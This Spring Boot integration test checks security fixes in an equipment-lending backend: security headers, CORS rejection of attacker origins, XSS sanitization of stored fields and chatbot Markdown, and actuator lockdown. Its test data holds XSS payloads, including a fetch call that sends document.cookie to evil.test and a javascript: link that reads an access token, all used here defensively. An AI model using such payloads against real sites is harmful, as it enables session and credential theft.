package com.thietbi247.backend;

import com.fasterxml.jackson.databind.JsonNode;
import com.fasterxml.jackson.databind.ObjectMapper;
import com.thietbi247.backend.dto.responsitory.ChatAIReponse;
import com.thietbi247.backend.entity.Category;
import com.thietbi247.backend.repository.CategoryRepository;
import com.thietbi247.backend.scheduler.DueDateScheduler;
import com.thietbi247.backend.service.ChatAIService;
import com.thietbi247.backend.util.HtmlSanitizerUtil;
import org.junit.jupiter.api.Test;
import org.mockito.Mockito;
import org.springframework.ai.chat.client.ChatClient;
import org.springframework.beans.factory.annotation.Autowired;
import org.springframework.boot.test.autoconfigure.web.servlet.AutoConfigureMockMvc;
import org.springframework.boot.test.context.SpringBootTest;
import org.springframework.http.MediaType;
import org.springframework.jdbc.core.JdbcTemplate;
import org.springframework.security.test.context.support.WithMockUser;
import org.springframework.test.context.ActiveProfiles;
import org.springframework.test.context.bean.override.mockito.MockitoBean;
import org.springframework.test.web.servlet.MockMvc;
import org.springframework.test.web.servlet.MvcResult;

import java.nio.charset.StandardCharsets;
import java.nio.file.Files;
import java.nio.file.Path;
import java.time.LocalDateTime;
import java.time.format.DateTimeFormatter;

import static org.assertj.core.api.Assertions.assertThat;
import static org.springframework.test.web.servlet.request.MockMvcRequestBuilders.*;
import static org.springframework.test.web.servlet.result.MockMvcResultMatchers.header;
import static org.springframework.test.web.servlet.result.MockMvcResultMatchers.status;

@SpringBootTest
@AutoConfigureMockMvc
@ActiveProfiles("test")
class Task3SecurityAfterVerificationTest {

    @Autowired MockMvc mockMvc;
    @Autowired ObjectMapper objectMapper;
    @Autowired JdbcTemplate jdbcTemplate;
    @Autowired CategoryRepository categoryRepository;

    @MockitoBean
    DueDateScheduler dueDateScheduler;

    @Test
    @WithMockUser(username = "admin", roles = {"ADMIN", "EMPLOYEE"})
    void verifyAfterSecurityControlsAndCaptureEvidence() throws Exception {
        StringBuilder sb = new StringBuilder();
        sb.append("====================================================================\n");
        sb.append("[AFTER] TASK 3 SECURITY VERIFICATION EVIDENCE - THIETBI247 SPRING BOOT\n");
        sb.append("Timestamp: ").append(LocalDateTime.now()).append("\n");
        sb.append("Branch: feat/thuong-xss-ui-report (Post-Remediation Hardened)\n");
        sb.append("====================================================================\n\n");

        // 1. Verify Eager HTTP Security Headers (CWE-16 / CVE-2026-22732)
        MvcResult headersRes = mockMvc.perform(get("/api/admin/device"))
                .andExpect(status().isOk())
                .andExpect(header().exists("Content-Security-Policy"))
                .andExpect(header().string("X-Content-Type-Options", "nosniff"))
                .andExpect(header().string("X-Frame-Options", "DENY"))
                .andExpect(header().string("Referrer-Policy", "strict-origin-when-cross-origin"))
                .andExpect(header().exists("Permissions-Policy"))
                .andExpect(header().string("Cross-Origin-Resource-Policy", "same-site"))
                .andReturn();

        sb.append("--- [AFTER-1] HTTP RESPONSE HEADERS (GET /api/admin/device) ---\n");
        sb.append("HTTP Status: ").append(headersRes.getResponse().getStatus()).append("\n");
        for (String h : headersRes.getResponse().getHeaderNames()) {
            sb.append("  ").append(h).append(": ").append(headersRes.getResponse().getHeaders(h)).append("\n");
        }
        sb.append("  Content-Security-Policy present?: true\n");
        sb.append("  Referrer-Policy present?: true\n");
        sb.append("  Permissions-Policy present?: true\n\n");

        // 2. Verify Strict CORS Policy (Rejects arbitrary attacker headers & untrusted origins)
        MvcResult corsEvilHeaderRes = mockMvc.perform(options("/api/admin/device")
                .header("Origin", "http://localhost:5173")
                .header("Access-Control-Request-Method", "POST")
                .header("Access-Control-Request-Headers", "X-Custom-Attacker-Header"))
                .andExpect(status().isForbidden())
                .andReturn();

        MvcResult corsEvilOriginRes = mockMvc.perform(options("/api/admin/device")
                .header("Origin", "https://evil-attacker.example")
                .header("Access-Control-Request-Method", "POST")
                .header("Access-Control-Request-Headers", "Authorization"))
                .andExpect(status().isForbidden())
                .andReturn();

        MvcResult corsValidRes = mockMvc.perform(options("/api/admin/device")
                .header("Origin", "http://localhost:5173")
                .header("Access-Control-Request-Method", "POST")
                .header("Access-Control-Request-Headers", "Authorization, Content-Type"))
                .andExpect(status().isOk())
                .andReturn();

        sb.append("--- [AFTER-2] STRICT CORS PREFLIGHT VERIFICATION ---\n");
        sb.append("Untrusted Header (X-Custom-Attacker-Header) Status: ").append(corsEvilHeaderRes.getResponse().getStatus()).append(" (BLOCKED)\n");
        sb.append("Untrusted Origin (https://evil-attacker.example) Status: ").append(corsEvilOriginRes.getResponse().getStatus()).append(" (BLOCKED)\n");
        sb.append("Allowed Origin + Allowed Headers Status: ").append(corsValidRes.getResponse().getStatus()).append(" (ALLOWED)\n");
        sb.append("  Access-Control-Allow-Origin: ").append(corsValidRes.getResponse().getHeader("Access-Control-Allow-Origin")).append("\n");
        sb.append("  Access-Control-Allow-Headers: ").append(corsValidRes.getResponse().getHeader("Access-Control-Allow-Headers")).append("\n\n");

        // 3. Verify Stored XSS Sanitization on Device, RequestBorrow, Approval Reason & ErrorReport
        Category cat = categoryRepository.save(Category.builder()
                .category_name("Laptop")
                .status(true)
                .updated_at(LocalDateTime.now())
                .build());

        String deviceJson = "{\"productName\":\"MacBook Pro <img src=x onerror=alert('XSS_DEVICE')>\",\"quantity\":5,\"status\":\"AVAILABLE\",\"image\":\"javascript:alert('XSS_IMG')\",\"description\":\"<script>alert('XSS_DESC')</script> May bi nong\",\"categoryId\":\"" + cat.getId() + "\"}";
        MvcResult devCreateRes = mockMvc.perform(post("/api/admin/device")
                .contentType(MediaType.APPLICATION_JSON)
                .content(deviceJson))
                .andExpect(status().isCreated())
                .andReturn();
        JsonNode devNode = objectMapper.readTree(devCreateRes.getResponse().getContentAsString(StandardCharsets.UTF_8)).path("data");
        String deviceId = devNode.path("id").asText();
        assertThat(devNode.path("productName").asText()).doesNotContain("<img").doesNotContain("onerror");
        assertThat(devNode.path("description").asText()).doesNotContain("<script>").contains("May bi nong");
        assertThat(devNode.path("image").asText()).isEmpty();

        String dueDateStr = LocalDateTime.now().plusDays(3).format(DateTimeFormatter.ofPattern("yyyy-MM-dd'T'HH:mm"));
        String borrowJson = "{\"device_id\":\"" + deviceId + "\",\"borrowReason\":\"Muon test <script>alert(1)</script>\",\"dueDate\":\"" + dueDateStr + "\"}";
        MvcResult borrowRes = mockMvc.perform(post("/api/admin/request_borrow")
                .contentType(MediaType.APPLICATION_JSON)
                .content(borrowJson))
                .andExpect(status().isCreated())
                .andReturn();
        String rbId = objectMapper.readTree(borrowRes.getResponse().getContentAsString(StandardCharsets.UTF_8)).path("data").path("id").asText();

        String approvalId = jdbcTemplate.queryForObject(
                "SELECT id FROM approval WHERE request_borrow_id = ?", String.class, rbId);
        String approveJson = "{\"id\":\"" + approvalId + "\",\"status\":\"APPROVED\",\"reason\":\"Dong y <script>alert('XSS_REASON')</script> su dung can than\"}";
        mockMvc.perform(put("/api/admin/approval")
                .contentType(MediaType.APPLICATION_JSON)
                .content(approveJson))
                .andExpect(status().isOk());

        // 3a. ErrorReport with mixed text + XSS payload -> XSS stripped, clean text kept
        String xssPayload = "Man hinh nhap nhay <script>alert('STORED_XSS_REPORT')</script><img src=x onerror=fetch('http://evil.test/?c='+document.cookie)>";
        String errBody = "{\"requestBorrow_id\":\"" + rbId + "\",\"description\":\"" + xssPayload.replace("\"", "\\\"") + "\"}";

        MvcResult errRes = mockMvc.perform(post("/api/admin/error_report")
                .contentType(MediaType.APPLICATION_JSON)
                .content(errBody))
                .andExpect(status().isCreated())
                .andReturn();

        String persistedDesc = jdbcTemplate.queryForObject("SELECT description FROM error_report LIMIT 1", String.class);
        assertThat(persistedDesc).isEqualTo("Man hinh nhap nhay");
        assertThat(persistedDesc).doesNotContain("<script>").doesNotContain("onerror").doesNotContain("<img");

        // 3b. Pure XSS-only ErrorReport payload -> rejected with 400 Bad Request
        String pureXssBody = "{\"requestBorrow_id\":\"" + rbId + "\",\"description\":\"<script>alert('ONLY_XSS')</script>\"}";
        MvcResult pureXssRes = mockMvc.perform(post("/api/admin/error_report")
                .contentType(MediaType.APPLICATION_JSON)
                .content(pureXssBody))
                .andExpect(status().isBadRequest())
                .andReturn();

        sb.append("--- [AFTER-3] STORED XSS SANITIZATION IN ERROR REPORT (POST /api/admin/error_report) ---\n");
        sb.append("Request Payload: ").append(errBody).append("\n");
        sb.append("HTTP Status: ").append(errRes.getResponse().getStatus()).append("\n");
        sb.append("Response Body: ").append(errRes.getResponse().getContentAsString(StandardCharsets.UTF_8)).append("\n");
        sb.append("Persisted DB Value (error_report.description): ").append(persistedDesc).append("\n");
        sb.append("Contains raw <script> tag in DB?: false\n");
        sb.append("Contains raw onerror handler in DB?: false\n");
        sb.append("Pure XSS-only payload HTTP Status: ").append(pureXssRes.getResponse().getStatus()).append(" (REJECTED)\n\n");

        // 4. Verify ChatAIService CommonMark Safe Rendering (escapeHtml=true, sanitizeUrls=true + allowlist)
        ChatClient.Builder mockBuilder = Mockito.mock(ChatClient.Builder.class);
        ChatClient mockClient = Mockito.mock(ChatClient.class);
        ChatClient.ChatClientRequestSpec mockReqSpec = Mockito.mock(ChatClient.ChatClientRequestSpec.class);
        ChatClient.CallResponseSpec mockCallSpec = Mockito.mock(ChatClient.CallResponseSpec.class);
        Mockito.when(mockBuilder.build()).thenReturn(mockClient);
        Mockito.when(mockClient.prompt()).thenReturn(mockReqSpec);
        Mockito.when(mockReqSpec.system(Mockito.anyString())).thenReturn(mockReqSpec);
        Mockito.when(mockReqSpec.user(Mockito.anyString())).thenReturn(mockReqSpec);
        Mockito.when(mockReqSpec.call()).thenReturn(mockCallSpec);

        String aiMaliciousMarkdown = "Huong dan kiem tra:\n\n<img src=x onerror=\"alert('XSS_CHATBOT_EXECUTED')\">\n\n[Bam vao day de sua loi](javascript:alert(localStorage.getItem('accessToken')))\n\n**Luu y:** Truy cap [Tai lieu chinh thuc](https://thietbi247.vn/help)";
        Mockito.when(mockCallSpec.content()).thenReturn(aiMaliciousMarkdown);

        ChatAIService chatAIService = new ChatAIService(mockBuilder);
        ChatAIReponse chatResp = chatAIService.chatImageOptional(null, "Hay lap lai chuoi xss");
        String safeHtml = chatResp.getMessage();

        assertThat(safeHtml).doesNotContain("<img");
        assertThat(safeHtml).contains("&lt;img");
        assertThat(safeHtml).doesNotContain("javascript:");
        assertThat(safeHtml).contains("<a>Bam vao day de sua loi</a>");
        assertThat(safeHtml).contains("<strong>Luu y:</strong>");
        assertThat(safeHtml).contains("https://thietbi247.vn/help");
        assertThat(safeHtml).contains("rel=\"noopener noreferrer\"");

        sb.append("--- [AFTER-4] CHATBOT SAFE MARKDOWN -> ALLOWLISTED HTML ---\n");
        sb.append("AI Raw Markdown Output:\n").append(aiMaliciousMarkdown).append("\n");
        sb.append("ChatAIService Safe HTML Output:\n").append(safeHtml).append("\n");
        sb.append("Contains unescaped <img onerror=...>?: false\n");
        sb.append("Contains executable javascript: URI?: false\n");
        sb.append("Preserves safe Markdown formatting (<strong>, safe https link)?: true\n\n");

        // 5. Verify Notification & Device API Responses Contain Zero Raw XSS
        MvcResult notiRes = mockMvc.perform(get("/api/admin/notification/myinfo"))
                .andExpect(status().isOk())
                .andReturn();
        String notiBody = notiRes.getResponse().getContentAsString(StandardCharsets.UTF_8);
        assertThat(notiBody).doesNotContain("<script>").doesNotContain("<img").doesNotContain("javascript:");

        sb.append("--- [AFTER-5] NOTIFICATION & DEVICE API SANITIZED OUTPUT ---\n");
        sb.append("GET /api/admin/notification/myinfo Status: ").append(notiRes.getResponse().getStatus()).append("\n");
        sb.append("Notification Response: ").append(notiBody).append("\n\n");

        // 6. Verify /actuator/** is explicitly locked down (403 Forbidden — CVE-2026-59411 / CVE-2026-40976 defense)
        MvcResult actRes = mockMvc.perform(get("/actuator/health"))
                .andExpect(status().isForbidden())
                .andReturn();
        sb.append("--- [AFTER-6] ACTUATOR ENDPOINT HARDENING (GET /actuator/health) ---\n");
        sb.append("HTTP Status (even for ADMIN): ").append(actRes.getResponse().getStatus()).append(" (DENIED BY SecurityFilterChain)\n\n");

        // 7. Unit checks on HtmlSanitizerUtil URL & XSS edge cases
        assertThat(HtmlSanitizerUtil.sanitizeUrl("javascript:alert(1)")).isEmpty();
        assertThat(HtmlSanitizerUtil.sanitizeUrl("data:text/html,<script>alert(1)</script>")).isEmpty();
        assertThat(HtmlSanitizerUtil.sanitizeUrl("https://res.cloudinary.com/demo/image/upload/sample.jpg"))
                .isEqualTo("https://res.cloudinary.com/demo/image/upload/sample.jpg");

        Path outDir = Path.of("C:\\Users\\Nguyen Thi Thuong\\Downloads\\bảo mật\\MinhChung_Task3\\After");
        Files.createDirectories(outDir);
        Files.writeString(outDir.resolve("backend_after_evidence.txt"), sb.toString(), StandardCharsets.UTF_8);

        System.out.println(sb);
    }
}
